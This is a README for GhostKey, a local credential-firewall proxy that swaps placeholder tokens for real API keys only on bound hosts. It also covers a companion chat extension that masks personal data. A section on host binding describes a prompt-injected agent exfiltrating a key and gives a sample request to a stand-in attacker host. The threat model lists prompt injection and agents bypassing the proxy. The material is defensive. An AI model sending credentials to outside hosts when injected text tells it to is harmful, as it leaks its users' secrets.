# GhostKey

Your AI agent knows your API keys. It logs them, echoes them, and can be tricked into sending them somewhere they shouldn't go. GhostKey makes sure it never had them in the first place.

*Agents send the ghost. Servers get the key.*

GhostKey keeps secrets and personal data out of AI, locally:

- **For agents: a credential firewall.** The agent is given a placeholder like `GHOST::openai-prod`. A local proxy swaps in the real key on the way out, but only for the hosts that key belongs to. Everywhere else, the placeholder is worthless.
- **For AI chats: a browser extension.** Paste a customer's email, PAN or card into ChatGPT, Claude or Gemini and the chat receives `[EMAIL_1]`, `[PAN_1]`, `[CARD_1]`. The reply shows the real values again, on your screen only. See [`extension/`](extension).

Site: **https://ghostkey.pune411.workers.dev**

---

## Status

GhostKey is **ready for a single-user workstation or a small team's dev machines**. It is not yet hardened for shared, multi-tenant infrastructure or audited for regulated environments.

Verified today:

- `go test -race ./...` passes, including end-to-end tests for exfiltration blocking, response scrubbing, streaming, tunneling and the audit hash chain.
- Tested live against real HTTPS services (httpbin.org, example.com) through the proxy.

Still to do: a HashiCorp Vault backend, HTTP/2 and WebSocket interception, and an external security audit.

---

## Quick start

```bash
brew tap jhaji2911/ghostkey https://github.com/jhaji2911/ghostkey
brew trust --formula jhaji2911/ghostkey/ghostkey   # Homebrew 7+ asks you to trust third-party formulae
brew install ghostkey
# or: go install github.com/jhaji2911/ghostkey/cmd/ghostkey@latest

ghostkey run -- claude              # or: python agent.py, npm run dev, aider, ...
```

![ghostkey run: the agent gets GHOST::openai, OpenAI receives the real key](docs/media/ghostkey-run.gif)

That's the whole setup. On first use GhostKey creates `~/.ghostkey` and a local CA. Then, every time it starts an agent, it:

1. **Takes the keys out of the agent's environment.** API keys it recognizes (OpenAI, Anthropic, GitHub, Stripe, Hugging Face) move into the OS keychain, and the agent gets `OPENAI_API_KEY=GHOST::openai` instead.
2. **Takes them out of the folder.** It finds keys in `.env` and other files the agent could read and offers to swap them for ghost tokens (`--yes` skips the question). The real key is stored before the file changes.
3. **Starts the proxy** for as long as the agent runs, unless one is already running (`ghostkey service install` keeps one up).
4. **Makes the agent trust GhostKey's certificate** through environment variables (OpenSSL, Python, curl, git, pip, Node), with no system-wide install and no sudo. Only programs that read the OS trust store directly, such as Go binaries on macOS, need `ghostkey ca install`.

```bash
ghostkey                            # status: keys, proxy, and whether this folder exposes any
ghostkey dashboard                  # where each key was used, what was blocked
ghostkey scan                       # find keys in a folder without starting anything
```

GhostKey won't swap a key it can't stand in for. AWS keys sign requests locally and never cross the network, and a Google API key could be for any Google API. `ghostkey scan` lists them with what to do instead.

For a key GhostKey doesn't recognize, say where it may go:

```bash
ghostkey vault add GHOST::billing --host api.billing.example.com
```

---

## How it works

```
 agent ──GHOST::openai-prod──▶ GhostKey ──sk-proj-…──▶ api.openai.com     ✓ bound host, header, HTTPS
                                  │
                                  ├──── GHOST::openai-prod in a URL or body ──▶ api.openai.com   ✗ 403, logged
                                  │
                                  └──── anything else, e.g. to evil.example ──▶ opaque TLS tunnel (never decrypted;
                                                                                the placeholder arrives, worthless)
```

1. **Ghost tokens.** Each real credential gets a placeholder. The agent's environment, context window and logs only ever contain the placeholder.
2. **Bound to hosts.** Every token has a policy: the hosts it may be sent to, the parts of a request it may appear in (header by default), and HTTPS only. A token with no policy is never injected. GhostKey fails closed.
3. **Only bound hosts are decrypted.** GhostKey intercepts TLS only for hosts some token is bound to. All other traffic passes through as an untouched tunnel, so GhostKey never sees it and certificate-pinned apps keep working.
4. **Responses are scrubbed.** If a server echoes the real key back (some APIs do, in error messages), GhostKey replaces it with the ghost token before the agent reads it. This works on streamed responses too, without buffering them.
5. **Keys live in the OS keychain.** The macOS Keychain or the Linux Secret Service holds the real values; `secrets.yaml` keeps only ghost names and policies. Secrets go to the OS tools on stdin, never as command-line arguments.
6. **Hash-chained audit log.** Every injection, block and scrub is written to NDJSON. Each line carries a SHA-256 of itself and of the line before, so `ghostkey audit verify` detects edited, deleted or reordered lines. Real values never appear in the log.

---

## Chat guard (browser extension)

A Chromium extension for ChatGPT, Claude and Gemini. A Rust detection engine compiled to WebAssembly ([`detect/`](detect)) finds personal data and keys using checksums, not just shapes (Verhoeff for Aadhaar, Luhn for cards, GSTIN check characters, IBAN mod-97). Matches are swapped for placeholders before the chat sees them, and restored in replies inside closed shadow roots that the chat site's scripts can't read.

Install it from the release zip with **Load unpacked**; details, detectors and limits are in [`extension/README.md`](extension/README.md).

---

## Dashboard

`ghostkey dashboard` opens **http://127.0.0.1:9877** (the proxy serves it too):

![The dashboard while agents make requests: per-key uses, a blocked attempt, a key that can't be swapped](docs/media/dashboard.gif)

- **Keys:** every ghost token, the variable it stands in for, the hosts it may be sent to, where the real value is stored, how often it was used and blocked, whether its traffic used post-quantum TLS, and when it was last used
- **Exposed in files:** real keys the last check found in the folder an agent works in, masked, with the fix for each
- **Activity:** every injection, block and scrub as it happens, filterable to blocks
- **Checks:** audit hash chain intact, keys in the keychain rather than plain text, CA constrained to your API hosts

It reads only the audit log and the scan report, neither of which contains a real value. It binds to localhost and refuses requests whose Host header isn't a loopback name, so a web page can't reach it through DNS rebinding.

---

## Post-quantum TLS

GhostKey's upstream connections use hybrid post-quantum key exchange (X25519MLKEM768, from NIST's ML-KEM) wherever the API supports it. On 10 December 2026, that was api.openai.com, api.anthropic.com and Cloudflare-fronted APIs; api.github.com still negotiated classical X25519. Every audit event records the key exchange that was used, and the dashboard shows the share.

This defends against "harvest now, decrypt later": traffic recorded today can't be decrypted by a future quantum computer. To refuse classical key exchange outright:

```yaml
proxy:
  require_pq: true   # API hosts without ML-KEM get a 403 with the reason, and it's logged
```

The local CA still signs with RSA. Certificate signatures only matter while a connection is live, and TLS clients don't accept post-quantum certificates yet.

---

## Why host binding matters

A placeholder alone isn't enough. If the proxy swaps `GHOST::openai-prod` for the real key on *any* request, a prompt-injected agent only has to send the placeholder to an attacker's server, and the proxy delivers the real key for it:

```
GET https://attacker.example/?k=GHOST::openai-prod
```

GhostKey never redeems a token for a host outside its policy. By default it doesn't decrypt hosts no token is bound to, so that request goes out through an opaque tunnel and attacker.example receives `GHOST::openai-prod`, which is worthless to it. The key never leaves.

To catch the attempt too, set `proxy.inspect_all: true`. GhostKey then decrypts every host, refuses the request with a 403 and records it, which is a useful signal that an agent has been prompt-injected:

```json
{"error":{"type":"ghostkey_blocked","message":"GhostKey refused to send GHOST::openai-prod to attacker.example: host is not in the token's policy."}}
```

On a token's own host, GhostKey always decrypts, so smuggling the token into a URL or a request body that an API might echo back, or sending it over plain HTTP, gets a 403 and an audit entry whatever `inspect_all` is set to.

---

## Policies

Built-in presets (by the first part of the token name):

| Token name | Hosts |
|---|---|
| `GHOST::openai…` | api.openai.com |
| `GHOST::anthropic…` | api.anthropic.com |
| `GHOST::github…` | api.github.com, uploads.github.com, github.com |
| `GHOST::gemini…` | generativelanguage.googleapis.com (header or `?key=`) |
| `GHOST::huggingface…`, `GHOST::hf…` | huggingface.co, router.huggingface.co, api-inference.huggingface.co |
| `GHOST::stripe…` | api.stripe.com |
| `GHOST::groq…`, `mistral…`, `deepseek…`, `openrouter…`, `together…`, `cohere…`, `perplexity…`, `xai…`, `fireworks…`, `replicate…`, `elevenlabs…` | that provider's API host |

Explicit policies override presets. In `~/.ghostkey/secrets.yaml` (written by `ghostkey vault add --host`):

```yaml
mappings:
  GHOST::billing: "real-key-here"
policies:
  GHOST::billing:
    hosts: [api.billing.example.com]   # or *.billing.example.com for subdomains
    in: [header]                       # header, query, body, path
    allow_http: false
```

Or in `ghostkey.yaml`, for the `env` backend:

```yaml
tokens:
  - ghost: GHOST::billing
    hosts: [api.billing.example.com]
```

---

## Hardening the local CA

GhostKey decrypts bound hosts with a CA that lives in `~/.ghostkey`. An unconstrained CA could sign for any site, so anyone who steals `ca.key` could impersonate any website to this machine. `ghostkey run` limits the CA to the hosts your keys are bound to, unless the CA is in the system trust store, since a new CA would break that trust. In that case, or if you only use `ghostkey start`, limit it yourself:

```bash
ghostkey ca regen --constrain    # CA may only sign for the hosts your tokens are bound to
ghostkey ca install
```

The new CA carries critical X.509 name constraints, which browsers and TLS libraries enforce themselves. Re-run it after binding a token to a new host.

---

## Configuration

`~/.ghostkey/ghostkey.yaml`:

```yaml
proxy:
  listen_addr: "127.0.0.1:9876"
  inspect_all: false      # true: decrypt every host and block stray ghost tokens
  require_pq: false       # true: only send keys over post-quantum TLS

vault:
  backend: file           # "file" or "env"
  file_path: "./secrets.yaml"
  watch_file: true        # hot-reload credentials and policies on change
  store: keychain         # keychain: real keys in the OS store; file: plain text

audit:
  enabled: true
  file_path: "./ghostkey-audit.ndjson"

dashboard:
  enabled: true
  listen_addr: "127.0.0.1:9877"
```

---

## CLI reference

```
ghostkey run [--yes] [--no-files] -- <cmd> [args...]  Run an agent with ghost tokens (sets up on first use; alias: wrap)
ghostkey                                              Status: keys, proxy, keys exposed in this folder
ghostkey scan [path] [--fix] [--check] [--json]       Find real keys an agent could read
ghostkey init [--force]                               Set up ~/.ghostkey without running anything
ghostkey start [-c config] [--listen addr] [-v]       Run the proxy on its own
ghostkey vault add <GHOST::name> [--host h] [--in p]  Add a credential and where it may be sent
ghostkey vault list | remove <GHOST::name>            List or remove credentials (real values never shown)
ghostkey vault migrate                                Move plain-text keys from secrets.yaml into the OS keychain
ghostkey dashboard [--no-open]                        Open the dashboard
ghostkey policy                                       Show where each token may be redeemed
ghostkey audit tail | stats                           Stream or summarise the audit log
ghostkey audit verify [file]                          Check the audit log's hash chain
ghostkey ca install | uninstall | show                Manage trust of the local CA
ghostkey ca regen [--constrain]                       New CA, optionally limited to bound hosts
ghostkey service install | uninstall | status | logs  Run as a login service (launchd / systemd --user)
ghostkey doctor | check                               Health checks: CA, trust, proxy, policies, audit chain
ghostkey version
```

---

## Threat model

**GhostKey protects against:**

- **Prompt injection and jailbreaks.** The agent can only reveal a placeholder. Sending the placeholder anywhere but its bound hosts gets nothing.
- **Key exfiltration through the proxy.** A token is never redeemed for an unbound host, in a disallowed part of a request, or over plain HTTP.
- **Echoed credentials.** Keys reflected back by a server are scrubbed before the agent reads them.
- **Log and context leakage.** Agent logs, traces and model context only ever contain placeholders.
- **Accidental commits and backups.** Code and config hold ghost tokens; real values live in the OS keychain, so `secrets.yaml` is safe to back up (`ghostkey scan` finds keys left in your files).

**GhostKey does not protect against:**

- Someone with OS-level access to the GhostKey process, or able to unlock your keychain (they can read the real keys).
- A compromised GhostKey binary.
- An agent that misuses a key *at its own provider*: GhostKey decides where a key may go, not what it may do there. Use scoped, least-privilege keys.
- An agent that bypasses the proxy by ignoring `HTTPS_PROXY`. Run untrusted agents in a sandbox whose only route out is GhostKey.

---

## Known limitations

- **One-time CA install.** Firefox and some runtimes (Node with its own CA bundle, Java) need the CA added separately.
- **HTTP/1.1 only on intercepted hosts.** HTTP/2, gRPC and WebSockets to bound hosts are not supported yet. Tunneled hosts are unaffected.
- **Request bodies over 10 MB** are not scanned for ghost tokens.
- **Response encodings.** GhostKey asks upstream for uncompressed responses and handles gzip. Other encodings are passed through unscrubbed.
- **Truncation.** The hash chain detects edits, deletions and reordering, but not the end of the file being cut off. Keep the last hash (`ghostkey audit verify` prints it) somewhere else if that matters.
- **Backends.** `file` (with keychain or plain-text storage) and `env`. Windows has no keychain support yet.

---

## Comparison

| | Env vars | Generic MITM proxy | Token-swap proxy without binding | GhostKey |
|---|---|---|---|---|
| Agent holds the real key | Yes | Yes | No | No |
| Placeholder sent to attacker gets the key | n/a | n/a | **Yes** | No: the placeholder goes out, not the key |
| Echoed keys hidden from the agent | No | No | Varies | Yes, streaming |
| Non-API traffic decrypted | No | Yes | Usually | No: tunneled |
| Tamper-evident audit | No | No | Rarely | Yes: hash chain |
| Keys at rest | Env/files | n/a | Usually a file | OS keychain |
| Post-quantum TLS, reported per request | No | No | No | Yes |

---

## Changelog

### v0.3.0: one command

- **`ghostkey run -- <agent>` is the whole setup.** It sets GhostKey up on first use and moves recognized keys from the agent's environment and folder into the keychain. It starts the proxy for the agent's lifetime and makes the agent trust GhostKey's CA through environment variables, with no system-wide install. `wrap` is now an alias of `run`; its `--port` and `--auto-env` flags are gone (the port comes from the config, and ghost variables are always set).
- **`ghostkey` with no arguments** shows status. Help groups the everyday commands first. The ASCII banner is gone.
- **Dashboard** redesigned around your keys: per-key uses, blocks, post-quantum share and last use; keys exposed in files; filterable activity; checks. The receipt image is gone.
- **`ghostkey scan`** no longer prints the matched line, which held the real key. `--fix` stores each key before replacing it, instead of deleting it from the file. Keys GhostKey can't stand in for (AWS, Google, Slack) are reported but left alone, and private keys are reported too. `--check` exits 1 for CI and git hooks.
- **Chat guard extension** for ChatGPT, Claude and Gemini: reversible placeholders for Aadhaar, PAN, GSTIN, IFSC, UPI, cards, IBAN, SSN, email, phone and API keys; restored values hidden from page scripts.
- **Names and addresses** via an opt-in on-device model (OpenMed PII, 33M parameters, Apache-2.0) running in the browser with ONNX Runtime.
- **`detect/`**: the Rust detection engine, built as WebAssembly for the extension.
- Release zips now include `ghostkey-chat-extension.zip`.
- **The local CA is limited to your API hosts by default.** `ghostkey run` gives the CA critical name constraints for the hosts your keys are bound to, and makes a new one when you add a key for a new provider. It leaves a CA alone if it's in the system trust store or is your own file.
- `ghostkey vault remove` (and `rm`) are aliases of `vault revoke`.

### v0.2.0: host binding and streaming scrubbing

**Security fixes. Upgrade if you use an earlier version.**

- **Ghost tokens were redeemed for any host.** Before v0.2.0, a prompt-injected agent could send a ghost token to any server and the proxy would substitute the real key. Every token is now bound to its hosts; sent anywhere else, it stays a placeholder.
- **Response "scrubbing" leaked keys to the agent.** Before v0.2.0, the response path replaced ghost tokens *with real keys*, so a server echoing a placeholder put the real key into the agent's context, and real keys echoed by a server were not removed. Responses now replace real keys with ghost tokens.
- **The audit log was not tamper-evident** despite being described that way. It is now hash-chained, with `ghostkey audit verify`.

New:

- Token policies: hosts, request parts, HTTPS-only; presets for 18 providers; fail-closed for unknown tokens.
- Only bound hosts are decrypted; everything else is an opaque tunnel. `proxy.inspect_all` to decrypt and police everything.
- Streaming response scrubbing that catches keys split across chunks without buffering server-sent events.
- `ghostkey policy`, `ghostkey audit verify`, `ghostkey vault add --host/--in/--allow-http`, `ghostkey ca regen --constrain`.
- Real keys stored in the macOS Keychain / Linux Secret Service by default; `ghostkey vault migrate` moves existing plain-text keys.
- Receipts dashboard at http://127.0.0.1:9877: totals, live feed, integrity checks, shareable receipt image.
- Post-quantum: every audit event records the TLS key exchange; `proxy.require_pq` refuses classical-only hosts.
- `ghostkey doctor` reports unbound tokens, plain-text keys and the audit chain's state.
- Fixed: bytes read ahead from an upstream connection were dropped between keep-alive requests.
- Fixed: piped input to `vault add` lost the confirmation line, so scripted adds always failed.

### v0.1.4

- `ghostkey wrap`, `ghostkey scan`, `ghostkey service`, `ghostkey doctor`, `ghostkey ca uninstall`
- Fixed module path so `go install` works

### v0.1.3: rewrite in Go

- Full TLS interception (fixes the HTTPS gap in the original Rust/eBPF prototype, [Ouroboros](https://github.com/jhaji2911/ouroboros))
- Hot-reload credential rotation, NDJSON audit log, single static binary for Linux, macOS and Windows
